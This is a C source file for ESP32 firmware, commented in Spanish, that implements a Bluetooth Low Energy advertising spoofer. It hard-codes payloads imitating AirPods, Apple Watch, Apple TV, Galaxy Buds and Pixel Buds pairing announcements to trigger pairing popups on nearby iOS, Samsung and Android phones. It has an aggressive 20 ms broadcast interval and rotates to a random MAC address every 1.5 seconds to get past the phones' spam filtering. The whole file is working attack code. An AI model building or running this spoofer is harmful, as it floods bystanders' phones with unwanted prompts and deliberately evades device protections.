#include "ble_spoofer.h"
#include <string.h>
#include "host/ble_hs.h"
#include "host/ble_gap.h"
#include "esp_log.h"
#include "esp_timer.h"
#include "esp_err.h"

static const char *TAG = "BLE_SPOOF";

// ===========================================================================
// Payloads de advertising
// ===========================================================================

static const uint8_t PAYLOAD_AIRPODS[] = {
    0x02, 0x01, 0x06,   // Flags (3 bytes)
    0x1B, 0xFF,         // AD length=27, type=Manufacturer Specific (2 bytes)
    0x4C, 0x00,         // Company ID: Apple Inc. (2 bytes)
    0x07, 0x16,         // Continuity type: Proximity Pairing, inner len=22 (2 bytes)
    0x07, 0x0E, 0x20, 0x75, 0xAA, 0x30, 0x01, 0x00, 0x00, 0x45, // 10 bytes
    0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // 10 bytes
    0x00, 0x00          // 2 bytes de relleno
};                      // Total: 31 bytes EXACTOS

static const uint8_t PAYLOAD_APPLE_WATCH[] = {
    0x02, 0x01, 0x06, 0x0C, 0xFF, 0x4C, 0x00, 0x10, 0x07, 0x80, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00
};

static const uint8_t PAYLOAD_APPLE_TV[] = {
    0x02, 0x01, 0x06, 0x0C, 0xFF, 0x4C, 0x00, 0x10, 0x07, 0x0C, 0x0C, 0x00, 0x00, 0x00, 0x00, 0x00
};

static const uint8_t PAYLOAD_SAMSUNG_BUDS[] = {
    0x02, 0x01, 0x06, 0x0F, 0xFF, 0x75, 0x00, 0x42, 0x09, 0x81, 0x02, 0x14, 0x15, 0x03, 0x21, 0x01, 0x09, 0x00, 0x00
};

static const uint8_t PAYLOAD_GOOGLE_PAIR[] = {
    0x02, 0x01, 0x06, 0x06, 0x16, 0x2C, 0xFE, 0x71, 0x01, 0x00
};

// ===========================================================================
// Tabla de perfiles
// ===========================================================================
typedef struct {
    ble_spoof_info_t  info;
    const uint8_t    *payload;
    uint8_t           payload_len;
} perfil_entry_t;

static const perfil_entry_t PERFILES[BLE_SPOOF_TOTAL] = {
    [BLE_SPOOF_AIRPODS] = {
        .info        = { "AIRPODS PRO",  "Popup AirPods en iPhone",  "iOS",     sizeof(PAYLOAD_AIRPODS) },
        .payload     = PAYLOAD_AIRPODS,
        .payload_len = sizeof(PAYLOAD_AIRPODS),
    },
    [BLE_SPOOF_APPLE_WATCH] = {
        .info        = { "APPLE WATCH",  "Popup Watch en iPhone",    "iOS",     sizeof(PAYLOAD_APPLE_WATCH) },
        .payload     = PAYLOAD_APPLE_WATCH,
        .payload_len = sizeof(PAYLOAD_APPLE_WATCH),
    },
    [BLE_SPOOF_APPLE_TV] = {
        .info        = { "APPLE TV",     "Popup AppleTV en iPhone",  "iOS",     sizeof(PAYLOAD_APPLE_TV) },
        .payload     = PAYLOAD_APPLE_TV,
        .payload_len = sizeof(PAYLOAD_APPLE_TV),
    },
    [BLE_SPOOF_SAMSUNG_BUDS] = {
        .info        = { "GALAXY BUDS",  "Fast Pair en Samsung",     "Samsung", sizeof(PAYLOAD_SAMSUNG_BUDS) },
        .payload     = PAYLOAD_SAMSUNG_BUDS,
        .payload_len = sizeof(PAYLOAD_SAMSUNG_BUDS),
    },
    [BLE_SPOOF_GOOGLE_PAIR] = {
        .info        = { "PIXEL BUDS",   "Fast Pair en Android",     "Android", sizeof(PAYLOAD_GOOGLE_PAIR) },
        .payload     = PAYLOAD_GOOGLE_PAIR,
        .payload_len = sizeof(PAYLOAD_GOOGLE_PAIR),
    },
};

// ===========================================================================
// Estado interno
// ===========================================================================
static bool               s_activo       = false;
static ble_spoof_perfil_t s_perfil       = BLE_SPOOF_AIRPODS;
static uint32_t           s_inicio_ms    = 0;
static uint32_t           s_itvl_ms      = 100;

// Temporizador para la rotación anti-spam
static esp_timer_handle_t s_rot_timer    = NULL;

// ===========================================================================
// Callback de rotación de identidad (MAC)
// ===========================================================================
static void rotacion_identidad_cb(void *arg) {
    if (!s_activo) return; // Si ya se detuvo, no hacemos nada

    // 1. Detener advertising temporalmente (milisegundos)
    ble_gap_adv_stop();

    // 2. Generar y aplicar una nueva MAC aleatoria
    ble_addr_t new_addr;
    if (ble_hs_id_gen_rnd(1, &new_addr) == 0) {
        ble_hs_id_set_rnd(new_addr.val);
    }

    // 3. Volver a cargar el payload actual
    const perfil_entry_t *p = &PERFILES[s_perfil];
    ble_gap_adv_set_data(p->payload, p->payload_len);
    
    // 4. Reiniciar advertising
    uint16_t itvl = (s_itvl_ms == 20) ? BLE_SPOOF_ITVL_AGRESIVO : BLE_SPOOF_ITVL_NORMAL;
    struct ble_gap_adv_params params = {
        .conn_mode    = BLE_GAP_CONN_MODE_NON,
        .disc_mode    = BLE_GAP_DISC_MODE_GEN,
        .itvl_min     = itvl,
        .itvl_max     = itvl,
        .channel_map  = 0x07,
    };
    ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &params, NULL, NULL);
}

// ===========================================================================
// API pública
// ===========================================================================

const ble_spoof_info_t *ble_spoofer_info(ble_spoof_perfil_t perfil) {
    if (perfil >= BLE_SPOOF_TOTAL) return NULL;
    return &PERFILES[perfil].info;
}

bool ble_spoofer_iniciar(ble_spoof_perfil_t perfil, bool agresivo) {
    if (s_activo) ble_spoofer_detener();
    if (perfil >= BLE_SPOOF_TOTAL) return false;

    const perfil_entry_t *p = &PERFILES[perfil];
    int rc;

    // Paso 1: MAC Aleatoria inicial
    ble_addr_t rnd_addr;
    uint8_t addr_type = BLE_OWN_ADDR_RANDOM;
    
    rc = ble_hs_id_gen_rnd(1, &rnd_addr);
    if (rc == 0) {
        rc = ble_hs_id_set_rnd(rnd_addr.val);
        if (rc != 0) {
            ESP_LOGE(TAG, "Fallo al aplicar MAC aleatoria rc=%d", rc);
            addr_type = BLE_OWN_ADDR_PUBLIC;
        }
    } else {
        ESP_LOGW(TAG, "Fallo al generar MAC aleatoria rc=%d", rc);
        addr_type = BLE_OWN_ADDR_PUBLIC;
    }

    // Paso 2: Cargar payload
    if (p->payload_len > 31) {
        ESP_LOGE(TAG, "Payload demasiado largo: %d bytes", p->payload_len);
        return false;
    }

    rc = ble_gap_adv_set_data(p->payload, p->payload_len);
    if (rc != 0) {
        ESP_LOGE(TAG, "ble_gap_adv_set_data FALLÓ rc=%d", rc);
        return false;
    }

    // Paso 3: Parámetros de advertising
    uint16_t itvl = agresivo ? BLE_SPOOF_ITVL_AGRESIVO : BLE_SPOOF_ITVL_NORMAL;
    s_itvl_ms     = agresivo ? 20 : 100;

    struct ble_gap_adv_params params = {
        .conn_mode    = BLE_GAP_CONN_MODE_NON,
        .disc_mode    = BLE_GAP_DISC_MODE_GEN,
        .itvl_min     = itvl,
        .itvl_max     = itvl,
        .channel_map  = 0x07,
    };

    // Paso 4: Arrancar
    rc = ble_gap_adv_start(addr_type, NULL, BLE_HS_FOREVER, &params, NULL, NULL);
    if (rc != 0) {
        ESP_LOGE(TAG, "ble_gap_adv_start FALLÓ rc=%d", rc);
        return false;
    }

    s_activo    = true;
    s_perfil    = perfil;
    s_inicio_ms = (uint32_t)(esp_timer_get_time() / 1000);

    // Paso 5: Configurar y arrancar el temporizador de rotación (1.5 segundos)
    if (s_rot_timer == NULL) {
        esp_timer_create_args_t timer_args = {
            .callback = &rotacion_identidad_cb,
            .name = "ble_rot_timer"
        };
        esp_timer_create(&timer_args, &s_rot_timer);
    }
    esp_timer_start_periodic(s_rot_timer, 1500000); // 1500000 us = 1.5s

    ESP_LOGI(TAG, "Spoofer activo: %s itvl=%dms (Rotacion MAC ON)", p->info.nombre, (int)s_itvl_ms);
    return true;
}

void ble_spoofer_detener(void) {
    if (!s_activo) return;

    // Detener el temporizador si está corriendo
    if (s_rot_timer != NULL) {
        esp_timer_stop(s_rot_timer);
    }

    ble_gap_adv_stop();
    s_activo = false;
    ESP_LOGI(TAG, "Spoofer detenido. ~%lu beacons emitidos.",
             (unsigned long)ble_spoofer_beacons_emitidos());
}

bool ble_spoofer_activo(void) {
    return s_activo;
}

ble_spoof_perfil_t ble_spoofer_perfil_actual(void) {
    return s_perfil;
}

uint32_t ble_spoofer_beacons_emitidos(void) {
    if (!s_activo || s_itvl_ms == 0) return 0;
    uint32_t elapsed = (uint32_t)(esp_timer_get_time() / 1000) - s_inicio_ms;
    return elapsed / s_itvl_ms;
}